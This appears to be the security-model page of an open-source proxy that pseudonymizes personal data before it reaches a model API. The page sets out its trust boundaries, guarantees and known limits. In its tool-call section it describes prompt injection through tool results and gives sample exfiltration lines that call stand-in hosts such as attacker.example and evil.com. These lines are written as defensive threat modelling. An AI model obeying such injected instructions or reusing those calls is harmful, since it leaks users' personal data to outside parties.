# Security model

veilgate reduces how much personal data reaches a third-party model API. It does not
make that data anonymous, and it does not catch everything. This page states what it
protects, what it does not, and why.

## Trust boundaries

```
 client (trusted) ──► veilgate (trusted, local) ──► upstream API (not trusted with PII)
   real values         detects, swaps, restores        sees tokens only
```

- **Client to veilgate:** same machine or same private network. It binds to `127.0.0.1`
  by default, and the Compose file publishes it on loopback only. Do not expose it to the
  internet. The proxy routes (`/v1/*`) have no authentication of their own. The session
  API (`/veil/*`) requires a secret, see below.
- **veilgate to upstream:** the boundary veilgate exists for. Detected values are replaced
  with tokens such as `<PERSON_1>` before the request leaves.

## Session mode

The proxy keeps nothing. The integrations that mask and restore in separate steps (the
clipboard tool, the Claude Code mod, the browser extension) cannot work that way: the
server keeps one token table per session, in memory, holding real values, until the
session is idle for `VEILGATE_SESSION_TTL` seconds (24 hours by default) or is dropped.

**It is never written in clear.** So that a restart does not break open conversations,
each table is also appended to a file in the user's veilgate folder (`journal/`), before
the masked text is returned. Every record is encrypted with AES-GCM under one key per user
kept in the operating system's keystore (Windows Credential Manager, the macOS Keychain,
the Secret Service on Linux), and bound to its file and position: a changed, swapped or
foreign file is refused and deleted, and the conversation is treated as lost. File names
are hashes of the session id, which may hold a name. Dropping a session, or 24 hours
without use, deletes its file; `veilgate setup --remove` deletes them all and the key.
With no keystore veilgate trusts, nothing is written and a restart loses the tables, as
before. `VEILGATE_JOURNAL=0` turns the journal off. A program running as the same user
can ask the keystore for the key, which is inside the trust boundary above.

A lost table is refused, never rebuilt in silence. Each table has a generation id; a
client that presents a generation the server no longer holds (after expiry, eviction or a
restart) gets a 409, because a fresh table would hand out `<PERSON_1>` again for someone
else. Restoring for a file write is strict: a label the session never issued is refused
instead of being written to disk. Responses carry counts, never the table's values.

Every `/veil/*` call must carry the header `x-veilgate-token`, equal to the secret in the
`token` file of the user's veilgate folder (`~/.config/veilgate/`, `%APPDATA%\veilgate\`).
The server creates it at its first start (32 random bytes, readable by the user only) and
keeps it after that; `veilgate setup` creates it too. The comparison takes constant time.
A program, or a web page on another port, that only guesses a session's name gets a 401.
What remains: a program running as the same user can read the file, then the values. That
is inside the trust boundary above (the same machine, the same user). `VEILGATE_SESSIONS=0`
turns the session API off when only the proxy is needed.

## What veilgate guarantees

| Property | How |
|---|---|
| No values kept | The value-to-token table is rebuilt from each request and dropped with it. No database, no disk writes. To avoid re-analyzing the whole conversation on every turn, detection results are cached in memory, keyed by a SHA-256 of each text block. The cache holds offsets and entity types only, never text or values, and keeps the last 4,096 blocks. |
| Nothing logged | Logs carry entity counts and timings only, never values or tokens. |
| No cross-request leakage | A token can only be restored to a value present in the same request, so one user's data cannot appear in another's response. Tokens already present in the incoming text (a pasted earlier answer) are never reassigned. |
| No cross-site use | Requests carrying a browser `Origin` header are refused unless that origin's host is in `VEILGATE_ALLOWED_ORIGINS` (loopback names by default). A web page you visit cannot drive the proxy or the demo, including through DNS rebinding. API clients send no `Origin` and are unaffected. |
| Honest health | `/healthz` runs detection on a known sentence, bypassing the cache, and checks the local model is reachable. It answers 503 with the reason when either fails. Integrations check it before sending. |
| Fail closed | If the local model does not answer, the request is refused (503) rather than sent with weaker detection, and the failure is not cached (`VEILGATE_LLM_ON_FAILURE=block`). Endpoints veilgate does not understand return 404. Unknown request fields, unknown content block types, server tools (web search, code execution) and malformed requests are refused. Image and document blocks are refused by default (`VEILGATE_ON_BINARY=block`), because veilgate cannot read them. Requests over `VEILGATE_MAX_CHARS` characters of text are refused (413). |
| Consistent tokens | The same value gets the same token on every turn of a conversation, so prompt caching upstream keeps working. |
| Masked everywhere | Every free-text string in the request is scanned, at any depth: messages, system prompt, tool results, citations, tool and schema descriptions, metadata. Only identifiers and schema syntax (`type`, `id`, `name`, `required`…) are left alone. Once a value is detected, every occurrence is masked, in any case, across line breaks, and for numbers with any separators; all variants share one token. |

## What it does not protect against

**Pseudonymization is not anonymization.** Under the GDPR (Art. 4(5)), data that can be
re-linked to a person with additional information is pseudonymized and remains personal
data. veilgate reduces exposure. It does not remove the need for a data processing
agreement with the API provider.

**Missed detections.** Detection is statistical and rule-based. Measured leak rates are in
[eval/RESULTS.md](eval/RESULTS.md) and their history in [eval/HISTORY.md](eval/HISTORY.md).
Known weak spots:

- Names written entirely in lowercase (`écris à élodie pascal`).
- Names inside English sentences, since the pipeline is French.
- Values inside JSON strings with no surrounding context.
- Identifiers specific to an organization (customer numbers, file references). These need
  custom rules.

**A determined employee.** The administrator's policy (`policy.toml`, see
[docs/CONFIGURATION.md](docs/CONFIGURATION.md#the-administrators-policy)) locks settings
against the employee's own file, environment variables and command-line flags, and the
Claude Code add-on refuses to send when the server is not running that policy. An employee
with admin rights, or who runs a modified veilgate or a fake server that imitates its
answers, can still get around it. Device management closes that: no admin rights, and an
allow-list of programs.

**Context.** Removing identifiers does not remove the profile. "The only female CFO of
our Lyon subsidiary" identifies a person without naming her.

**Content veilgate never rewrites:**

- `thinking` blocks. The API signs them and requires them back byte for byte, so they may
  show tokens rather than real values.
- Tool names and schema keywords. They are identifiers, and renaming them would break the
  tool. Tool and parameter descriptions are masked.
- Image and document blocks. They are refused unless `VEILGATE_ON_BINARY=pass`, and in that
  mode they go upstream **unmasked**.

**Model behavior.** Models sometimes change a token's case (`<Person_1>`); restoration
accepts it. Only the bracketed form is restored: a bare `PERSON_1` or `IP_1` in generated
code is an identifier and is left alone. A token the model invents (`<PERSON_9>` when only
one person exists) is left as is.

**The Claude Code add-on depends on Claude Code.** Claude Code skips an add-on it cannot load
and goes on without it. A separate settings hook blocks prompts in that case (see
[INTEGRATIONS.md](docs/INTEGRATIONS.md#claude-code-mod)). It sees that the add-on runs, not
that it masks well: a Claude version that changes how content reaches the add-on is covered
only where the add-on notices and withholds it. Someone who can edit the settings can remove
the hook.

**Tool-call arguments keep labels unless policy says otherwise.** A tool argument is a
destination the model chooses. A prompt injection in a tool result (a web page, an email)
can ask it to call `fetch("https://attacker.example/?d=<IBAN_1>")` or to run a shell
command with `<NIR_1>` in it. So:

- On the proxy, no tool's arguments are restored by default. `VEILGATE_RESTORE_TOOLS`
  lists the tools that need real values (`send_mail,write_file`), or `*` for all.
- In the Claude Code mod, only file writes inside the working directory (Write, Edit,
  MultiEdit, NotebookEdit) and local reads (Read, Glob, Grep) get real values. Shell, web
  and MCP calls keep labels. A file written through shell redirection therefore contains
  labels; the mod tells the model to use the file tools instead.
- Tokens inside a URL are never restored, in text or in tool arguments, streamed or not.
- The Claude Code mod leaves the working directory's path unmasked. Claude Code checks a
  tool's path against its permission rules before the mod can put real values back, so a
  masked path would fail those checks. A folder named after a person therefore reaches
  Claude in clear. The Cowork file server does not have this limit: it masks names in
  paths and resolves them back itself.
- A label glued to a host name or an email address (`<PERSON_1>.attacker.example`,
  `x.<PERSON_1>.evil.com`, `<PERSON_1>@evil.com`) is never restored either, even when the
  stream cuts it in pieces: a DNS lookup or a mail would carry the value out.
- `tests/test_attacks.py` tries these routes (URLs, split URLs, host names, emails,
  base64, a planted label) on every API format, plain and streamed, with every tool
  allowed real values. None gets a value out.
- What remains, kept in that suite as an expected failure: a tool allowed real values
  receives them in any shape the model writes, such as a script that a later command runs.
  The control lowers this risk; it cannot remove it.

**The detection cache on a shared proxy.** Cached results return in microseconds, fresh
ones in seconds. Someone sharing the proxy could time a request to learn whether an exact
text was processed recently. On a proxy shared by several people, set
`VEILGATE_CACHE_SIZE=0`.

**The upstream key.** API keys are forwarded unchanged. veilgate does not store them.

**The demo page.** `/` and `/demo/run` call upstream with the server's own
`ANTHROPIC_API_KEY`, with the model set by the operator, and have no authentication
beyond the origin check. They are on by default for local use and
off in the container image (`VEILGATE_DEMO=0`). Anyone who can reach the demo can spend
that key.

## Reporting a vulnerability

Please use GitHub's private vulnerability reporting on this repository rather than a
public issue.
